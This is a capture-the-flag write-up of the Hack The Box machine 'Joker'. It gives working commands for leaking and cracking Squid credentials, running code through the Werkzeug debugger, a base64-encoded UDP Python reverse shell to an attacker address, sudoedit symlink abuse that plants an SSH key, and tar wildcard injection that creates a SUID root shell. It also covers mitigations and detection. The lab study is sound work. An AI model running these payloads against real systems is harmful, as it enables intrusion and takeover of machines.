# Joker

![image.png](image.png)

# Context

Lab link: [https://app.hackthebox.com/machines/Joker](https://app.hackthebox.com/machines/Joker)

Suggested tools: `nmap`, `curl`, `proxychains`, `tftp`, `john`, `python`, `sudoedit`, `tar`

Tactics: Reconnaissance → Credential Access → Initial Access → Execution → Privilege Escalation → Privilege Escalation

# Scenario

Joker can be a very tough machine for some as it does not give many hints related to the correct path, although the name does suggest a relation to wildcards. It focuses on many different topics and provides an excellent learning experience.

# Initial Scan and Fingerprinting

Full TCP nmap scan (`nmap -sC -sV -p- joker.htb`) revealed only two open ports: `22/tcp` running OpenSSH 7.3p1 (Ubuntu 16.04-era), and `3128/tcp` running Squid http-proxy 3.5.12. No web server exposed directly on port 80/443, which is unusual and suggests the Squid proxy is the intended pivot to reach internal-only services. A follow-up UDP scan (`sudo nmap -sU --top-ports 20 -sV --version-intensity 0 joker.htb`) resolved most common UDP ports as cleanly `closed`, except `68/udp` and `69/udp` (TFTP), which remained `open|filtered` — consistent with TFTP's known behavior of not responding to generic probes, suggesting a real open TFTP service worth enumerating further.

```bash
$ nmap -sC -sV -p- -v joker.htb -oN nmap.txt         
Discovered open port 22/tcp on 10.129.1.116
Discovered open port 3128/tcp on 10.129.1.116
Completed SYN Stealth Scan at 13:51, 105.50s elapsed (65535 total ports)

PORT     STATE SERVICE    VERSION
22/tcp   open  ssh        OpenSSH 7.3p1 Ubuntu 1ubuntu0.1 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 88:24:e3:57:10:9f:1b:17:3d:7a:f3:26:3d:b6:33:4e (RSA)
|   256 76:b6:f6:08:00:bd:68:ce:97:cb:08:e7:77:69:3d:8a (ECDSA)
|_  256 dc:91:e4:8d:d0:16:ce:cf:3d:91:82:09:23:a7:dc:86 (ED25519)
3128/tcp open  http-proxy Squid http proxy 3.5.12
|_http-server-header: squid/3.5.12
|_http-title: ERROR: The requested URL could not be retrieved
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

$ sudo nmap -sU --top-ports 20 -sV --version-intensity 0 joker.htb
[sudo] password for kali: 
Starting Nmap 7.993 ( https://nmap.org ) at 2026-12-25 15:30 -0500
Nmap scan report for joker.htb (10.129.1.116)
Host is up (0.029s latency).

PORT      STATE         SERVICE      VERSION
68/udp    open|filtered tcpwrapped
69/udp    open|filtered tftp
[...]
```

# Breakthrough 1 TFTP Config Leaking Squid Credentials

A UDP scan revealed `69/udp` (tftp) in an ambiguous `open|filtered` state while other common ports resolved cleanly to `closed`, suggesting a real but silent service. Manually guessing a Squid-specific path (`get /etc/squid/passwords`) succeeded, leaking an Apache `apr1` password hash for the `kalamari` realm user seen earlier in the proxy's Basic Auth prompt. The hash was cracked instantly with John the Ripper against `rockyou.txt`, yielding credentials `kalamari:ihateseafood`.

```bash
$ tftp joker.htb                            
tftp> get /etc/squid/passwords
tftp> quit
                                                                                                                             
$ cat passwords 
kalamari:$apr1$zyzBxQYW$pL360IoLQ5Yum5SLTph.l0
                                                                                                                             
$ echo 'kalamari:$apr1$zyzBxQYW$pL360IoLQ5Yum5SLTph.l0' > hash.txt
                                                                                                                             
$ john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
Warning: detected hash type "md5crypt", but the string is also recognized as "md5crypt-long"
Use the "--format=md5crypt-long" option to force loading these as that type instead
Using default input encoding: UTF-8
Loaded 1 password hash (md5crypt, crypt(3) $1$ (and variants) [MD5 512/512 AVX-512 16x3])
Will run 4 OpenMP threads
Note: Passwords longer than 5 [worst case UTF-8] to 15 [ASCII] rejected
Press 'q' or Ctrl-C to abort, 'h' for help, almost any other key for status
ihateseafood     (kalamari)     
1g 0:00:00:07 DONE (2026-12-25 15:37) 0.1383g/s 1012Kp/s 1012Kc/s 1012KC/s ihateyou456!..ihatepz
```

# Breakthrough 2 Internal URL Shortener via Proxy Access

With valid Squid proxy credentials (`kalamari:ihateseafood`), a port sweep against `127.0.0.1` through the authenticated proxy returned `200` only on port `80`, with all other candidate ports returning Squid's own `503` (consistent, trustworthy negative signal this time since auth succeeded). Port 80 serves a custom URL-shortener web app named "Shorty," with a form to submit a URL plus an optional alias, a privacy checkbox, and a `/list/` page.

```bash
$ curl -x http://kalamari:ihateseafood@10.129.1.116:3128 http://127.0.0.1
<title>Shorty</title>
<h2>Create a Shorty-URL!</h2>
<form action="" method="post">
  <input type="text" name="url" id="url">
  <input type="text" id="alias" name="alias">
  <input type="checkbox" name="private" id="private">
</form>
<a href="/">new</a> | <a href="/list/">list</a>
```

![image.png](image%201.png)

# Breakthrough 3 Werkzeug Debugger RCE

Submitting a malformed URL (empty `url` parameter) to the Shorty app's shorten form triggered an unhandled `AttributeError` in `/var/www/shorty/utils.py`'s `validate_url()`, surfacing Werkzeug's interactive debugger with `EVALEX=true` and an embedded `SECRET` in the page source — meaning PIN authentication was never enforced for this session. Using a valid frame ID from the traceback alongside the leaked secret, arbitrary Python execution was confirmed via the debugger's `cmd=` query parameter.

```bash
$ curl -v -x http://kalamari:ihateseafood@10.129.1.116:3128 -X POST http://127.0.0.1/ -d "alias=test"
< HTTP/1.1 500 Internal Server Error
< Content-Type: text/html; charset=utf-8
< X-XSS-Protection: 0
< Server: Werkzeug/0.10.5-dev Python/2.7.12+
< Date: Fri, 25 Dec 2026 20:56:38 GMT
< X-Cache: MISS from joker
< X-Cache-Lookup: MISS from joker:3128
< Transfer-Encoding: chunked
< Via: 1.1 joker (squid/3.5.12)
< Connection: keep-alive
< 
<!DOCTYPE HTML PUBLIC "-//W3C//DTD HTML 4.01 Transitional//EN"
  "http://www.w3.org/TR/html4/loose.dtd">
<html>
  <head>
    <title>AttributeError: 'NoneType' object has no attribute 'find' // Werkzeug Debugger</title>
    <link rel="stylesheet" href="?__debugger__=yes&amp;cmd=resource&amp;f=style.css" type="text/css">
    <!-- We need to make sure this has a favicon so that the debugger does not by
         accident trigger a request to /favicon.ico which might change the application
         state. -->
    <link rel="shortcut icon" href="?__debugger__=yes&amp;cmd=resource&amp;f=console.png">
    <script type="text/javascript" src="?__debugger__=yes&amp;cmd=resource&amp;f=jquery.js"></script>
    <script type="text/javascript" src="?__debugger__=yes&amp;cmd=resource&amp;f=debugger.js"></script>
    <script type="text/javascript">
      var TRACEBACK = 140509185552528,
          CONSOLE_MODE = false,
          EVALEX = true,
          SECRET = "9Qn6udPIQO5y2LTtT8qQ";
[...]

$ curl -x http://kalamari:ihateseafood@10.129.1.116:3128 \
  -G "http://127.0.0.1/" \
  --data-urlencode "__debugger__=yes" \
  --data-urlencode "cmd=__import__('os').popen('id').read()" \
  --data-urlencode "frm=140509185556432" \
  --data-urlencode "s=9Qn6udPIQO5y2LTtT8qQ"
  
>>> __import__('os').popen('id').read()
'uid=1000(werkzeug) gid=1000(werkzeug) groups=1000(werkzeug)\n'
```

## UDP Reverse Shell

With confirmed RCE via the Werkzeug debugger (Breakthrough 3), the next step was establishing an interactive shell rather than one-shot command execution. Outbound ICMP from the target produced no response, so TCP egress was not assumed blocked purely from that result since different protocols can be filtered independently. A direct UDP connectivity test was run first and succeeded, followed later by an explicit bounded TCP test which confirmed TCP egress is genuinely filtered (silent drop, no RST) while UDP egress works. A raw `bash -i >& /dev/udp/...` and plain `nc -u` shell both connected but were highly unstable, dropping individual characters mid-command due to UDP's lack of delivery guarantees and no retransmission. The shell was upgraded to a Python `pty.spawn()`-based reverse shell over UDP, delivered base64-encoded to avoid quote-escaping conflicts inside the single `cmd=` debugger parameter, and backgrounded with a trailing `&` so the single-threaded Werkzeug dev server would not hang waiting on the blocking `pty.spawn()` call. This produced a noticeably more stable interactive shell as `werkzeug`.

```bash
$ curl -x http://kalamari:ihateseafood@10.129.159.164:3128 -G "http://127.0.0.1/" --data-urlencode "__debugger__=yes" --data-urlencode "cmd=__import__('os').popen('ping -c 4 10.10.17.7').read()" --data-urlencode "frm=140509185556432" --data-urlencode "s=9Qn6udPIQO5y2LTtT8qQ"
(no ICMP observed on attacker-side tcpdump)

$ curl -x http://kalamari:ihateseafood@10.129.1.116:3128 -G "http://127.0.0.1/" --data-urlencode "__debugger__=yes" --data-urlencode "cmd=__import__('socket').socket(__import__('socket').AF_INET,__import__('socket').SOCK_DGRAM).sendto('test',('10.10.17.7',4444))" --data-urlencode "frm=140509185556432" --data-urlencode "s=9Qn6udPIQO5y2LTtT8qQ"
>>> 4

$ nc -lvnp 4444 -u
listening on [any] 4444 ...
connect to [10.10.17.7] from (UNKNOWN) [10.129.1.116] 56975
test

$ curl -x http://kalamari:ihateseafood@10.129.159.164:3128 -G "http://127.0.0.1/" --data-urlencode "__debugger__=yes" --data-urlencode "cmd=__import__('os').popen('timeout 5 nc -zv 10.10.17.7 4444 2>&1').read()" --data-urlencode "frm=140164875295824" --data-urlencode "s=WeOk1dBdY4ZeZ6sXl5pK" --max-time 15
>>> ''
(nothing received on TCP listener, confirming TCP egress blocked)

$ curl -x http://kalamari:ihateseafood@10.129.159.164:3128 -G "http://127.0.0.1/" --data-urlencode "__debugger__=yes" --data-urlencode "cmd=__import__('os').popen('timeout 5 bash -c \"which socat python python3 nc perl\"').read()" --data-urlencode "frm=140164875295824" --data-urlencode "s=WeOk1dBdY4ZeZ6sXl5pK" --max-time 15
>>> '/usr/bin/python\n/usr/bin/python3\n/bin/nc\n/usr/bin/perl\n'

$ echo 'import socket,os,pty
s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM)
s.connect(("10.10.17.7",4444))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
pty.spawn("/bin/bash")' | base64 -w0
aW1wb3J0IHNvY2tldCxvcyxwdHkKcz1zb2NrZXQuc29ja2V0KHNvY2tldC5BRl9JTkVULHNvY2tldC5TT0NLX0RHUkFNKQpzLmNvbm5lY3QoKCIxMC4xMC4xNy43Iiw0NDQ0KSkKb3MuZHVwMihzLmZpbGVubygpLDApCm9zLmR1cDIocy5maWxlbm8oKSwxKQpvcy5kdXAyKHMuZmlsZW5vKCksMikKcHR5LnNwYXduKCIvYmluL2Jhc2giKQo=

$ curl -x http://kalamari:ihateseafood@10.129.159.164:3128 -G "http://127.0.0.1/" --data-urlencode "__debugger__=yes" --data-urlencode "cmd=__import__('os').system('echo aW1wb3J0IHNvY2tldCxvcyxwdHkKcz1zb2NrZXQuc29ja2V0KHNvY2tldC5BRl9JTkVULHNvY2tldC5TT0NLX0RHUkFNKQpzLmNvbm5lY3QoKCIxMC4xMC4xNy43Iiw0NDQ0KSkKb3MuZHVwMihzLmZpbGVubygpLDApCm9zLmR1cDIocy5maWxlbm8oKSwxKQpvcy5kdXAyKHMuZmlsZW5vKCksMikKcHR5LnNwYXduKCIvYmluL2Jhc2giKQo= | base64 -d | nohup python - >/dev/null 2>&1 &')" --data-urlencode "frm=140164875295824" --data-urlencode "s=WeOk1dBdY4ZeZ6sXl5pK" --max-time 10
>>> 0

$ nc -u -lvnp 4444
listening on [any] 4444 ...
connect to [10.10.17.7] from (UNKNOWN) [10.129.159.164] 42102
werkzeug@joker:~$ id
id
uid=1000(werkzeug) gid=1000(werkzeug) groups=1000(werkzeug)
werkzeug@joker:~$

# Stabilize the session
# Remote (after getting a basic shell):
python3 -c 'import pty; pty.spawn("/bin/bash")'

# Local (Ctrl-Z to background the shell, then):
stty raw -echo; fg

# Back on remote:
export TERM=xterm SHELL=/bin/bash
export PS1='$ '
stty rows 50 cols 200
reset
```

# Breakthrough 4 Sudoedit Wildcard Abuse via Symlink

`sudo -l` revealed `werkzeug` may run `sudoedit` as `alekos` with no password on any path matching `/var/www/*/*/layout.html`, with `sudoedit_follow` enabled in the `sudoers` Defaults, meaning sudo follows symlinks when editing. The directory `/var/www/shorty/data/` is group-writable by `werkzeug` and satisfies the two-level wildcard pattern, so a symlink was created there named `layout.html` pointing to `/home/alekos/.ssh/authorized_keys`. Invoking `sudo -u alekos -e /var/www/shorty/data/layout.html` (not `sudo -u alekos sudoedit ...`, which fails to match the `sudoers` rule) opens the real target through the symlink as `alekos`. Setting `SUDO_EDITOR` to a custom script that writes an attacker-controlled SSH public key into the file (instead of interacting with the default `nano` editor over an unstable connection) successfully overwrote `authorized_keys`, granting direct SSH access as `alekos`.

```bash
$ sudo -l
Matching Defaults entries for werkzeug on joker:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, sudoedit_follow, !sudoedit_checkdir

User werkzeug may run the following commands on joker:
    (alekos) NOPASSWD: sudoedit /var/www/*/*/layout.html

$ ln -s /home/alekos/.ssh/authorized_keys /var/www/shorty/data/layout.html

$ ls -la /var/www/shorty/data/layout.html
lrwxrwxrwx 1 werkzeug werkzeug 33 Dec 25 23:55 /var/www/shorty/data/layout.html -> /home/alekos/.ssh/authorized_keys

$ cat << 'EOF' > /tmp/editor.sh
> #!/bin/sh
> echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDCPfWFDIOGVhGa9tbO0Fwq//iWsLyKBsc3UFR3pfJb12LqYOaTepAnDHuhhHdbrHiQ6JSohRGnKievv9GeFF5wchJY4pCgugLaFc0NhvBYQsOXndUkLnynMd1S+A/nLS9p/tbJL8iRUrQEjZ5aKEXwJBhQVljHnYrYjzgX/9gWdS9Ihkk44i2lzVrGYc3YryKqh7Zyta0JJMUAXStv0TIY7aI6MFWosri1+Kc40hLaSdlvYjtqtB4CAX4Ht8ZY2TFA852Y4/Czzzh7Pz8WbJ5C2s9Ueb1TVmf35vFBFlLebN4K0AlwZmjOv5mrsUhcKniF9aH2wXev64Q0h01VAk6B39SLqxTHbkVlER6WR2rsYM8m0tov0PXBjizTz9JMxBE= kali@kali" > "$1"
> EOF
$ chmod +x /tmp/editor.sh
$ cat /tmp/editor.sh
#!/bin/sh
echo "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDCPfWFDIOGVhGa9tbO0Fwq//iWsLyKBsc3UFR3pfJb12LqYOaTepAnDHuhhHdbrHiQ6JSohRGnKievv9GeFF5wchJY0bZGSQOucl2DGJMlOe3f7Yc2GwDmUFK20hm4rLlIV3J9P6t4lYO7BHveQsGGADBU4pCgugLaFc0NhvBYQsOXndUkLnynMd1S+A/nLS9p/tbJL8iRUrQEjZ5aKEXwJBhQVljHnYrYjzgX/9gWdS9Ihkk44i2lzVrGYc3YryKqh7Zyta0JJMUAXStv0TIY7aI6MFWosri1AmwLg/0T+7/wg392ZTgo9Whn9tpSV9lQ3hj6Prg4cyuHyzBL1BESonNAsGGNdGeg+Kc40hLaSdlvYjtqtB4CAX4Ht8ZY2TFA852Y4/Czzzh7Pz8WbJ5C2s9Ueb1TVmf35vFBFlLebN4K0AlwZmjOv5mrsUhcKniF9aH2wXev64Q0h01VAk6B39SLqxTHbkVlER6WR2rsYM8m0tov0PXBjizTz9JMxBE= kali@kali" > "$1"
$ SUDO_EDITOR=/tmp/editor.sh sudo -u alekos -e /var/www/shorty/data/layout.html
$ cat /home/alekos/.ssh/authorized_keys
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDCPfWFDIOGVhGa9tbO0Fwq//iWsLyKBsc3UFR3pfJb12LqYOaTepAnDHuhhHdbrHiQ6JSohRGnKievv9GeFF5wchJY0bZGSQOucl2DGJMlOe3f7Yc2GwDmUFK20hm4rLlIV3J9P6t4lYO7BHveQsGGADBU4pCgugLaFc0NhvBYQsOXndUkLnynMd1S+A/nLS9p/tbJL8iRUrQEjZ5aKEXwJBhQVljHnYrYjzgX/9gWdS9Ihkk44i2lzVrGYc3YryKqh7Zyta0JJMUAXStv0TIY7aI6MFWosri1AmwLg/0T+7/wg392ZTgo9Whn9tpSV9lQ3hj6Prg4cyuHyzBL1BESonNAsGGNdGeg+Kc40hLaSdlvYjtqtB4CAX4Ht8ZY2TFA852Y4/Czzzh7Pz8WbJ5C2s9Ueb1TVmf35vFBFlLebN4K0AlwZmjOv5mrsUhcKniF9aH2wXev64Q0h01VAk6B39SLqxTHbkVlER6WR2rsYM8m0tov0PXBjizTz9JMxBE= kali@kali

$ ssh -i joker_alekos alekos@joker.htb

Last login: Sat May 20 16:38:08 2017 from 10.10.13.210
alekos@joker:~$ id
uid=1001(alekos) gid=1001(alekos) groups=1001(alekos),1000(werkzeug)
alekos@joker:~$ 
alekos@joker:~$ cat user.txt 
REDACTED
```

# Breakthrough 5 Root via Tar Wildcard Expansion

A `backup/` directory containing timestamped `dev-<unix-timestamp>.tar.gz` files, all owned by `root` and generated continuously every 5 minutes, indicated an active root-run cron job archiving the `development/` directory with a bare wildcard (`tar cf ... *`). Since `alekos` owns and can write into `development/`, two specially-named empty files were planted to exploit GNU tar's inability to distinguish option flags from filenames during shell wildcard expansion: `--checkpoint=1` and `--checkpoint-action=exec=sh shell.sh`, alongside a payload script `shell.sh` that copies `/bin/bash` to `/tmp/rootbash` and sets its SUID bit. When the next cron cycle fired, the wildcard expanded to include these as literal tar arguments, causing the root-owned tar process to execute `shell.sh` as root.

```bash
alekos@joker:~$ ls -lah backup/
total 12M
drwxrwx--- 2 root   alekos  20K Dec 26 00:10 .
drwxr-xr-x 7 alekos alekos 4.0K May 19  2017 ..
[...]
-rw-r----- 1 root   alekos  40K Dec 25 23:55 dev-1798235701.tar.gz
-rw-r----- 1 root   alekos  40K Dec 26 00:00 dev-1798236001.tar.gz
-rw-r----- 1 root   alekos  40K Dec 26 00:05 dev-1798236301.tar.gz
-rw-r----- 1 root   alekos  40K Dec 26 00:10 dev-1798236601.tar.gz

alekos@joker:~$ cd /home/alekos/development/
alekos@joker:~/development$ echo '#!/bin/sh
> cp /bin/bash /tmp/rootbash
> chmod +s /tmp/rootbash' > shell.sh
alekos@joker:~/development$ chmod +x shell.sh
alekos@joker:~/development$ echo "" > "--checkpoint=1"
alekos@joker:~/development$ echo "" > "--checkpoint-action=exec=sh shell.sh"
alekos@joker:~/development$ ls
application.py  --checkpoint-action=exec=sh shell.sh  __init__.py  shell.sh  templates  views.py
--checkpoint=1  data                                  models.py    static    utils.py

# Wait 5 mins
alekos@joker:~/development$ ls -lah /tmp/rootbash 
-rwsr-sr-x 1 root root 1018K Dec 26 00:15 /tmp/rootbash

# What actually was run using tar by Cron
tar cf /home/alekos/backup/dev-<timestamp>.tar.gz --checkpoint-action=exec=sh shell.sh --checkpoint=1 application.py data __init__.py models.py shell.sh static templates utils.py views.py

rootbash-4.3$ /tmp/rootbash -p
rootbash-4.3# cat /root/root.txt 
REDACTED
```

# Patterns and Themes

## Werkzeug Debug Console RCE via Exposed Secret

Flask apps built on Werkzeug ship a developer debugger that's meant to run only on a local dev machine — when an unhandled exception happens, instead of a generic error page, it shows an interactive traceback in the browser, complete with a console that lets you run arbitrary Python right there in the page. That's deliberately powerful, which is exactly why it's dangerous if the app is ever deployed this way facing anyone but the developer themselves.

**Conditions:**

| # | Condition | How Confirmed |
| --- | --- | --- |
| 1 | Target app running with `debug=True`, reachable over the network | Traceback HTML served instead of a generic 500 error |
| 2 | Debugger's authorizing secret (`s=`) is exposed | Embedded directly in the traceback page's own HTML/JS, no need to brute-force the PIN |
| 3 | A valid frame ID (`frm=`) is obtainable | Scraped from any `<div class="frame" id="frame-...">` in the traceback — any frame works for commands with no frame-local dependencies |
| 4 | `__debugger__=yes` + `cmd=`/`frm=`/`s=` parameters accepted on a reachable endpoint | Confirmed via GET request with urlencoded Python payload |
| 5 | No additional PIN challenge actually enforced | `EVALEX=true` with the secret already present in-page means the PIN gate was never active for this session |

**Scoring:** VIABLE — all 5 conditions confirmed; `os.popen('id').read()` returned `uid=1000(werkzeug) gid=1000(werkzeug)`, direct shell-equivalent code execution as the app's service account.

**Attack Mechanics:** `cmd` parameter carries arbitrary Python (`__import__('os').popen('id').read()`), executed server-side in the scope of whichever `frm` frame is specified — the frame choice is irrelevant to the exploit's success for commands with no dependency on frame-local variables (`request`, `url`, etc.), it only matters if you need something already in scope at that point in the call stack. The `s=` secret is the actual authorization gate; it isn't guessed or brute-forced here because it was never hidden from the attacker — the traceback page that discloses the vulnerability also discloses the credential needed to exploit it.

**Root Cause:** Not a CVE — this is Werkzeug's debug console working exactly as designed, deployed somewhere it should never be reachable. Werkzeug's own documentation explicitly warns against enabling debug mode outside local development.

**Defsec:** Never enable `debug=True` in any environment reachable beyond localhost — there is no patch, only configuration discipline. Monitor for requests containing `__debugger__`, `cmd=`, or repeated traceback-page hits as a strong indicator of exploitation attempts. If debug tooling is genuinely needed non-locally, gate it behind its own independent authentication layer, not reliance on the PIN mechanism alone (which has its own documented brute-force weaknesses in other contexts, separate from this specific bypass).

## Sudoedit Wildcard Abuse via Symlink Following

`sudoedit` lets a user open and edit a specific file as someone else (here, as `alekos`), gated by a `sudoers` rule naming which file paths are allowed. The rule here uses a wildcard — `/var/www/*/*/layout.html` — meaning "any file named `layout.html`, two folders deep under `/var/www`." The problem: sudo only checks that the *name* matches that shape. It never confirms the file is actually a real file sitting where it's supposed to be, which opens the door to pointing that name at something else entirely.

**Conditions:**

| # | Condition | How Confirmed |
| --- | --- | --- |
| 1 | A `sudoedit`/`sudo -e` rule exists with a wildcard spanning two or more path segments | `sudo -l` → `(alekos) NOPASSWD: sudoedit /var/www/*/*/layout.html` |
| 2 | `sudoedit_follow` is enabled in Defaults | Present explicitly in `sudo -l` output |
| 3 | A directory matching the wildcard's shape is writable by the lower-privileged user | `/var/www/shorty/data/` — two levels under `/var/www`, group-writable by `werkzeug` |
| 4 | A symlink can be planted at the exact matching filename, pointing at the real target | `ln -s /home/alekos/.ssh/authorized_keys /var/www/shorty/data/layout.html` |
| 5 | The real target exists and is writable by the impersonated user | `/home/alekos/.ssh/authorized_keys` present (empty, 0644, owned by `alekos`) |
| 6 | `SUDO_EDITOR`/`EDITOR`/`VISUAL` is honored, allowing a non-interactive "editor" substitute | `SUDO_EDITOR=/tmp/editor.sh sudo -u alekos -e ...` — script echoes attacker key into `$1` unconditionally |

**Scoring:** VIABLE — all 6 conditions confirmed; `cat /home/alekos/.ssh/authorized_keys` showed the attacker's public key written in, immediately followed by successful `ssh -i joker_alekos alekos@joker.htb` and `user.txt` read.

**Attack Mechanics:** The sudoers policy validates `/var/www/shorty/data/layout.html` purely as a string against the glob pattern — it matches, so the command is authorized. At execution time, with `sudoedit_follow` enabled, `sudoedit` resolves that path's symlink and operates on its real target (`authorized_keys`) instead, running with `alekos`'s own privileges. Rather than opening an interactive editor to make the edit by hand, `SUDO_EDITOR` is pointed at a throwaway script that `sudoedit` invokes non-interactively, passing the (resolved) temp file path as `$1` — the script writes the attacker's SSH public key directly, with no manual interaction required. The net effect: a policy meant to let `werkzeug` edit one harmless website template instead lets it append an attacker-controlled SSH key to another user's `authorized_keys`, yielding a full interactive shell as that user.

**Root Cause:** Two stacked weaknesses — (1) CWE-706 (Use of Incorrectly-Resolved Name or Reference): the sudoers wildcard authorizes based on unresolved path shape, not verified file identity; (2) CWE-59 (Improper Link Resolution Before File Access / Symlink Following): `sudoedit_follow` causes the privileged operation to transparently follow a symlink to a target never actually vetted by the policy. `SUDO_EDITOR` substitution is a legitimate, documented sudo feature used here purely as an automation convenience, not an independent vulnerability.

**Defsec:** Never grant wildcard `sudoedit`/`sudo` rules spanning writable parent directories — a wildcard should resolve to a fixed, non-attacker-writable path whenever possible, or be scoped with `sudoedit_checkdir` enabled (not disabled, as seen here with `!sudoedit_checkdir`) so sudo verifies no component of the path is a symlink or attacker-controlled before editing. Disable `sudoedit_follow` unless there's a specific, reviewed reason to allow symlink targets. Audit any directory a lower-privileged service account can write to for whether it falls inside a wildcarded sudo rule's matching scope. Monitor for `ln -s` creation immediately preceding a `sudo -u <user> -e`/`sudoedit` invocation, and for `SUDO_EDITOR`/`VISUAL`/`EDITOR` set to non-standard paths at the moment of a sudoedit call.

## Root Cron Privilege Escalation via Tar Wildcard Injection

A root-owned scheduled job periodically runs `tar` with a `*` wildcard to back up a directory you can write into. Before `tar` ever starts, your shell expands that `*` into a plain list of filenames and hands them to `tar` as arguments — and `tar` can't tell a real filename from a command-line flag once it's just a string in that list. If you name a file to look exactly like one of `tar`'s own options, the privileged process reads it as a flag instead of as something to archive.

**Conditions:**

| # | Condition | How Confirmed |
| --- | --- | --- |
| 1 | A root-owned cron/scheduled job runs `tar` with an unquoted wildcard over an attacker-writable directory | `backup/` filled with root-owned `.tar.gz` files appearing every ~300s |
| 2 | Attacker can create arbitrarily-named files in the directory being archived | `alekos` owns `/home/alekos/development/` |
| 3 | A filename can be crafted matching a real `tar` flag syntax, specifically `--checkpoint-action=exec=<cmd>` | `echo "" > "--checkpoint-action=exec=sh shell.sh"` |
| 4 | A companion filename forces checkpointing frequently enough to guarantee near-immediate trigger | `echo "" > "--checkpoint=1"` |
| 5 | Glob/alphabetical ordering places the injected "filenames" early enough in the argument list to be parsed as flags before the archive operation completes | `-` sorts before alphanumeric names, confirmed via `ls` ordering |
| 6 | The payload script is a valid shell script, present and executable, in the same directory | `shell.sh` — copies `/bin/bash` to `/tmp/rootbash`, sets setuid |

**Scoring:** VIABLE — all 6 conditions confirmed; actual invoked command recovered directly from the exploited result: `tar cf /home/alekos/backup/dev-<timestamp>.tar.gz --checkpoint-action=exec=sh shell.sh --checkpoint=1 application.py data __init__.py models.py shell.sh static templates utils.py views.py` — `/tmp/rootbash` appeared as `-rwsr-sr-x root root` within one cron cycle (~5 min), and `rootbash -p` yielded a root shell, confirmed via `root.txt` read.

**Attack Mechanics:** Shell glob expansion happens client-side, before `tar` is ever invoked — the privileged process has no way to know its argument list came from a wildcard rather than a hand-typed command line. `--checkpoint-action=exec=<command>` is a legitimate, documented GNU tar feature meant to run a command at each checkpoint during long archiving operations (originally a progress/debugging aid); pairing it with `--checkpoint=1` forces a checkpoint on every single file, guaranteeing the injected command fires almost immediately rather than only after an arbitrarily large checkpoint interval. Because cron invokes `tar` as root, the injected `shell.sh` executes with root privileges — copying `/bin/bash` to a world-executable path and setting the setuid bit produces a durable root shell outside the original exploit path entirely.

**Root Cause:** CWE-88 (Argument Injection or Modification) — the "Unix wildcard/glob injection" variant, cataloged publicly in DefenseCode's 2014 "Unix Wildcards Gone Wild" research covering this exact `tar`/`chown`/`rsync` family. Not a CVE — `tar` itself behaves exactly as documented; the vulnerability is entirely in how the surrounding automation invokes it (unquoted wildcard against an attacker-writable directory), the same "legitimate feature, misused trust boundary" shape as the sudoedit finding on this same box, but a distinct mechanism (argument injection vs. symlink/name resolution).

**Defsec:** Never run privileged batch operations (`tar`, `chown`, `rsync`, `rm`) with unquoted/unvalidated wildcards against a directory writable by a lower-privileged account. If a wildcard is unavoidable, prefix with `--` (`tar cf archive.tar.gz -- *`) to tell GNU tools "everything after this is a filename, not a flag," or enumerate files explicitly rather than globbing. Audit cron/systemd-timer jobs running as root for any wildcard expansion over a directory not exclusively root-controlled. Monitor for unusually-named files (leading `--`) appearing in directories feeding privileged automation, and for `tar`/similar processes spawning unexpected child processes (the `--checkpoint-action` tell).

# Attack Architecture

```mermaid
flowchart TD
    %% Main path (systems / loot)
    A[Kali attacker box] --> B[joker.htb]
    B --> C[kalamari:ihateseafood]
    C --> D[Shorty app 127.0.0.1:80]
    D --> E[RCE as werkzeug]
    E --> F[alekos SSH access]
    F --> G[user.txt]
    G --> H[rootbash SUID]
    H --> I[root.txt]

    %% Techniques on the side
    B -.-> T1[Squid proxy loopback ACL]
    C -.-> T2[TFTP config leak]
    D -.-> T3[Werkzeug debugger RCE]
    E -.-> T4[UDP reverse shell]
    F -.-> T5[sudoedit wildcard symlink]
    G -.-> T6[tar wildcard checkpoint injection]

    %% Colors
    style A fill:#1e3a5f,stroke:#4a6fa5,color:#fff
    style B fill:#1e3a5f,stroke:#4a6fa5,color:#fff
    style D fill:#1e3a5f,stroke:#4a6fa5,color:#fff
    style C fill:#2d6a4f,stroke:#40916c,color:#fff
    style E fill:#2d6a4f,stroke:#40916c,color:#fff
    style F fill:#2d6a4f,stroke:#40916c,color:#fff
    style G fill:#2d6a4f,stroke:#40916c,color:#fff
    style H fill:#2d6a4f,stroke:#40916c,color:#fff
    style I fill:#2d6a4f,stroke:#40916c,color:#fff

    style T1 fill:#5c1a1a,stroke:#c1121f,color:#fff
    style T2 fill:#5c1a1a,stroke:#c1121f,color:#fff
    style T3 fill:#5c1a1a,stroke:#c1121f,color:#fff
    style T4 fill:#5c1a1a,stroke:#c1121f,color:#fff
    style T5 fill:#5c1a1a,stroke:#c1121f,color:#fff
    style T6 fill:#5c1a1a,stroke:#c1121f,color:#fff
```

# Attack Chain

| Stage | Detail | MITRE |
| --- | --- | --- |
| Reconnaissance | Full TCP scan of joker.htb reveals only 22/tcp (OpenSSH) and 3128/tcp (Squid http-proxy 3.5.12) | T1595.001 |
| Discovery | Unauthenticated proxy requests to `127.0.0.1` succeed while requests to the external hostname require Basic Auth, exposing a loopback ACL inconsistency | T1046 |
| Discovery | UDP scan of the target finds 69/udp (tftp) in an ambiguous state after other ports resolved cleanly closed | T1046 |
| Credential Access | TFTP read of `/etc/squid/passwords` leaks an apr1 hash for the kalamari Squid realm user | T1552.001 |
| Credential Access | john cracks the apr1 hash against rockyou.txt, yielding kalamari:ihateseafood | T1110.002 |
| Initial Access | Authenticated Squid proxy access reaches an internal-only "Shorty" URL-shortener app on the target's loopback port 80 | T1133 |
| Execution | Triggering an unhandled AttributeError in Shorty surfaces a Werkzeug debugger with `EVALEX` enabled and an embedded secret, enabling arbitrary Python execution as werkzeug | T1190 |
| Command and Control | A base64-encoded Python pty.spawn() reverse shell is delivered over UDP (confirmed TCP egress blocked) for a stable interactive session | T1071.001 |
| Discovery | Enumeration of sudo -l reveals werkzeug may run sudoedit as alekos on any path matching `/var/www/*/*/layout.html` | T1033 |
